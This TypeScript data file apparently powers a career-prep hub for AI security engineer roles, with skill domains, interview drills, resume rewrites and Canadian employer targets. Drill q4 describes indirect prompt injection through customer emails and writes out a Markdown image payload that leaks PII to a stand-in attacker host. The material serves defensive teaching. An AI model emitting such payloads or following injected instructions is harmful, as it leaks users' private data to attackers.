import type { EmployerTarget, InterviewDrill, SkillDomain } from "@/types/hub";

export const SKILL_DOMAINS: SkillDomain[] = [
  {
    id: "s_swe",
    name: "Production Software & API Engineering",
    area: "Core SWE",
    target: 4,
    defaultVal: 5,
    howToClose: "Already a core strength—frame your years of shipping production services as secure engineering leadership."
  },
  {
    id: "s_llm",
    name: "LLM Apps, RAG, Tool Calling & Agents",
    area: "Core AI",
    target: 4,
    defaultVal: 4,
    howToClose: "Focus on security failure modes of RAG embeddings, context poisoning, and multi-step tool chains."
  },
  {
    id: "s_aws",
    name: "AWS Cloud Security (IAM, STS, KMS, CloudTrail)",
    area: "Cloud Security",
    target: 4,
    defaultVal: 3,
    howToClose: "Complete Week 2 AWS tasks + Built-in Lab 3 (IAM Least-Privilege Audit) and write a real append-only IAM policy."
  },
  {
    id: "s_owasp",
    name: "OWASP LLM (2026), Agentic Risks & MITRE ATLAS",
    area: "AI Threat Models",
    target: 4,
    defaultVal: 2,
    howToClose: "Finish Week 1 OWASP 2026 guide + PortSwigger Web LLM labs + write your AgentGuard 1-page Threat Model."
  },
  {
    id: "s_redteam",
    name: "Automated AI Red Teaming (Promptfoo, PyRIT, garak)",
    area: "AI Red Teaming",
    target: 4,
    defaultVal: 2,
    howToClose: "Run Promptfoo + PyRIT against your Week 3 vulnerable RAG app and publish a Before/After CI report."
  },
  {
    id: "s_mcp",
    name: "MCP / Agent Identity, Scoped Tokens & Tool Firewalls",
    area: "Agentic Security",
    target: 4,
    defaultVal: 2,
    howToClose: "Pass Built-in Lab 4 (MCP Firewall Simulator) and build the FastAPI AgentGuard Policy Proxy in Week 4."
  },
  {
    id: "s_appsec",
    name: "AppSec & API Flaws (BOLA/IDOR, SSRF, XSS, Semgrep)",
    area: "AppSec",
    target: 4,
    defaultVal: 3,
    howToClose: "Pass Built-in Lab 1 + PortSwigger Access Control labs + wire Semgrep into GitHub Actions."
  },
  {
    id: "s_gov",
    name: "Forensic Telemetry, Incident Triage & Canadian Compliance",
    area: "Governance & IR",
    target: 4,
    defaultVal: 3,
    howToClose: "Pass Built-in Lab 5 (14-Minute Agentic Breach Triage) and implement hash-chained audit traces in Week 5."
  }
];

export const INTERVIEW_DRILLS: InterviewDrill[] = [
  {
    id: "q1",
    category: "Architecture · Most Asked",
    difficulty: "Senior",
    question:
      "Design a multi-tenant RAG system on AWS where Tenant A can never access Tenant B's data—even if Tenant A achieves 100% prompt injection.",
    contextHint: "Think deterministic enforcement layers, JWT derivation, vector filtering, KMS, and CI verification.",
    rubric: [
      "Explicitly state that system prompts are untrusted and cannot be relied upon for tenant isolation.",
      "Derive tenant_id strictly from a verified JWT/OIDC claim at the backend API layer—never accept tenant_id as an LLM tool argument.",
      "Enforce deterministic isolation in retrieval: mandatory metadata pre-filtering or per-tenant vector namespaces/collections.",
      "Encrypt documents & indices via AWS KMS (optionally per-tenant CMKs for regulated banking data) and strip internal metadata before chunks enter context.",
      "Verify continuously with Promptfoo RBAC/cross-tenant red-team tests in GitHub Actions."
    ],
    antiPatterns: [
      "Relying on 'You must only answer for Tenant A' in the system prompt.",
      "Post-filtering results with a second LLM call instead of deterministic retrieval filtering."
    ]
  },
  {
    id: "q2",
    category: "Agentic AI · Top 2026 Topic",
    difficulty: "Staff",
    question:
      "Product wants an internal AI agent to take real production actions (issue customer refunds, update CRM records, restart AWS staging services). How do you design the security boundary?",
    contextHint: "Separate planning from execution. Address identity, schemas, approvals, and kill switches.",
    rubric: [
      "Insert a deterministic Tool-Call Policy Proxy between the agent runtime and downstream APIs.",
      "Assign the agent its own non-human identity with short-lived, task-scoped OAuth/AWS STS credentials (zero shared admin keys).",
      "Enforce per-role tool allowlists, strict Pydantic schema validation, and hard business limits (e.g., max refund threshold) outside the model.",
      "Require Human-in-the-Loop (HITL) approval for destructive or state-changing tools, plus an instant session Kill Switch.",
      "Log a correlated, tamper-evident forensic trail joining user -> prompt hash -> tool call -> API outcome."
    ],
    antiPatterns: [
      "Giving the agent container broad AWS IAM credentials directly.",
      "Letting the LLM generate raw SQL or arbitrary HTTP requests."
    ]
  },
  {
    id: "q3",
    category: "Defending Against Agentic Attackers",
    difficulty: "Senior",
    question:
      "Following Canadian breaches like Bell Canada and Interac, an attacker uses an autonomous AI agent to probe our APIs and pre-production portals and exfiltrate data in under 15 minutes. How do we harden and contain it?",
    contextHint: "Address exposed pre-prod/back-office portals, machine-speed behavioral detection, and automated containment.",
    rubric: [
      "Remove staging, pre-production, and back-office admin tools from the public internet (Zero Trust/VPN + phishing-resistant MFA) and prohibit real customer PII in non-prod.",
      "Move beyond slow human login heuristics to behavioral API anomaly detection (unusual object enumeration, rapid valid-token exfiltration bursts, off-pattern tool sequences).",
      "Implement automated containment playbooks (SOAR / AWS Lambda) that auto-revoke tokens or freeze sessions in seconds rather than waiting for human SOC review.",
      "Run continuous external attack-surface discovery and automated broken-access-control checks against your own staging and production endpoints."
    ],
    antiPatterns: [
      "Relying solely on WAF rate limits or manual SOC alert queues that respond in hours."
    ]
  },
  {
    id: "q4",
    category: "AppSec + Next.js / React",
    difficulty: "Senior",
    question:
      "An LLM summarizes untrusted external customer emails and renders Markdown inside a Next.js/React internal support dashboard. What attack paths exist and how do you eliminate them?",
    contextHint: "Trace indirect prompt injection all the way to the browser DOM and network layer.",
    rubric: [
      "Identify Indirect Prompt Injection: hidden instructions inside an external email hijack the LLM summary.",
      "Identify Markdown Image/Link Exfiltration: attacker makes the LLM output `![x](https://attacker.com/?leak=PII)` so the browser leaks data automatically when rendering.",
      "Mitigate in the browser: strict Content Security Policy (CSP) blocking arbitrary external image/connect origins, strict Markdown sanitizer, zero `dangerouslySetInnerHTML`, and URL allowlisting.",
      "Mitigate at the LLM layer: ensure the summarizer has zero write tools and strictly scoped read context (only that single email)."
    ],
    antiPatterns: [
      "Saying 'we use React so XSS is impossible' while allowing raw Markdown HTML or unguarded external image tags."
    ]
  },
  {
    id: "q5",
    category: "DevSecOps & Engineering Velocity",
    difficulty: "Senior",
    question:
      "Our product engineers ship prompt, RAG, and agent changes 20 times per week. How do you secure them without becoming a slow approval bottleneck?",
    contextHint: "Think paved roads, reusable SDKs, tiered risk reviews, and CI/CD automation.",
    rubric: [
      "Build 'paved roads': a shared internal LLM/MCP gateway SDK that automatically injects auth, Bedrock Guardrails, PII redaction, and audit logging.",
      "Automate baseline checks in GitHub Actions: Semgrep for code/API auth flaws + Promptfoo red-team regression suites on prompt/tool PRs.",
      "Use risk-tiered reviews: low-risk read-only prompt tweaks ship automatically on green CI; manual security review triggers only for new write tools, new data sources, or regulated PII."
    ],
    antiPatterns: [
      "Requiring manual security sign-off tickets for every prompt tweak."
    ]
  },
  {
    id: "q6",
    category: "Forensics & Canadian Compliance",
    difficulty: "Staff",
    question:
      "An internal AI agent leaked customer records to an unauthorized external endpoint. Walk me through your forensic investigation and compliance response in Canada.",
    contextHint: "Cover immediate containment, log correlation, root-cause replay, and PIPEDA / Quebec Law 25.",
    rubric: [
      "Immediate containment first: trigger session Kill Switch, revoke agent OAuth/STS credentials, and block the destination egress endpoint.",
      "Reconstruct the full chain via correlated trace_id: which user/trigger initiated the run, exact retrieved context/document hash (to check for indirect prompt injection), model version, and exact payload sent.",
      "Scope the exposed data precisely (PII types, affected count) and partner with Legal/Privacy on Canadian PIPEDA (Real Risk of Significant Harm) and Quebec Law 25 reporting obligations.",
      "Fix deterministically (egress allowlist, tenant lock, schema validation)—never treat a system-prompt tweak as a complete remediation."
    ],
    antiPatterns: [
      "Deleting compromised agent containers before preserving logs/artifacts.",
      "Claiming the fix is 'updating the prompt to tell the AI not to leak data'."
    ]
  }
];

export const RESUME_REFRAMES = [
  {
    before: "Built a RAG chatbot with Next.js, Python, and AWS.",
    after:
      "Architected a multi-tenant RAG platform on AWS with deterministic JWT-derived vector isolation, scoped IAM roles, and CSP-hardened Next.js output rendering to prevent cross-tenant leakage and Markdown exfiltration."
  },
  {
    before: "Integrated LLM tool calling with internal REST APIs.",
    after:
      "Engineered a deterministic FastAPI tool-call policy proxy for LLM/MCP agents featuring per-role allowlists, Pydantic schema enforcement, HITL approval gates, and hash-chained CloudWatch audit trails."
  },
  {
    before: "Set up GitHub Actions CI/CD pipelines and unit tests.",
    after:
      "Embedded automated AI red-teaming (Promptfoo mapped to OWASP LLM 2026) and Semgrep SAST gates into GitHub Actions, blocking prompt injection, excessive agency, and BOLA regressions pre-merge."
  },
  {
    before: "Managed AWS deployments, Lambda functions, and environment variables.",
    after:
      "Hardened AWS workloads with least-privilege IAM policies, STS short-lived tokens, Secrets Manager rotation, and private pre-production isolation to eliminate static-credential blast radius."
  }
];

export const EMPLOYER_TARGETS: EmployerTarget[] = [
  {
    id: "e1",
    company: "TD Bank / RBC / CIBC / BMO",
    category: "Canadian Bank & Fintech",
    location: "Toronto / Hybrid / Canada",
    compRange: "$135k – $215k CAD",
    roles: "Senior AI Security Engineer, Lead AI Security Automation Engineer",
    angle: "Highlight AWS Security, Canadian CCCS Agentic Threat context, PIPEDA auditability, and deterministic guardrails.",
    careersUrl: "https://jobs.td.com/"
  },
  {
    id: "e2",
    company: "EQ Bank & State Street Canada",
    category: "Canadian Bank & Fintech",
    location: "Toronto, ON (Hybrid)",
    compRange: "$130k – $217k CAD",
    roles: "Senior AI Security Engineer, Senior Agentic AI Engineer (Cybersecurity Platforms)",
    angle: "Directly hiring in late 2026 for Python + cloud security automation and agentic defense platforms.",
    careersUrl: "https://www.eqbank.ca/about-us/careers"
  },
  {
    id: "e3",
    company: "Wealthsimple & Affirm Canada",
    category: "Canadian Bank & Fintech",
    location: "Remote Canada / Toronto",
    compRange: "$160k – $230k CAD",
    roles: "Senior Security Automation & Detection Engineer, Staff Product Security Engineer",
    angle: "High engineering bar—lead with your AgentGuard repo, Promptfoo CI benchmarks, and full-stack Next.js/Python AppSec depth.",
    careersUrl: "https://www.wealthsimple.com/en-ca/careers"
  },
  {
    id: "e4",
    company: "1Password",
    category: "Canadian Tech & AI Hub",
    location: "Remote Canada",
    compRange: "$165k – $240k+ CAD",
    roles: "Senior Product Security Engineer (AI & Identity), Security Software Engineer",
    angle: "Massive focus on identity, secrets, and securing enterprise AI agents—AgentGuard's scoped identity design aligns directly.",
    careersUrl: "https://1password.com/careers"
  },
  {
    id: "e5",
    company: "Cohere & Shopify",
    category: "Canadian Tech & AI Hub",
    location: "Toronto / Remote Canada",
    compRange: "$175k – $260k+ CAD",
    roles: "Senior AI Security Engineer, LLM Red Team / Application Security Engineer",
    angle: "Emphasize deep hands-on LLM architecture mastery, PyRIT/Promptfoo automation, and building paved-road security tooling.",
    careersUrl: "https://cohere.com/careers"
  },
  {
    id: "e6",
    company: "Remote US AI Security & Agentic SOC Startups",
    category: "Remote US Security & AI",
    location: "Remote (Canada-friendly)",
    compRange: "$190k – $300k+ USD",
    roles: "Senior / Founding AI Security Engineer, Security Software Engineer (Python + AWS)",
    angle: "Huge 2026 VC funding wave in agentic identity, AI governance, and automated defense. Your SWE + LLM + Next.js full-stack profile is rare gold here.",
    careersUrl: "https://wellfound.com/jobs"
  }
];
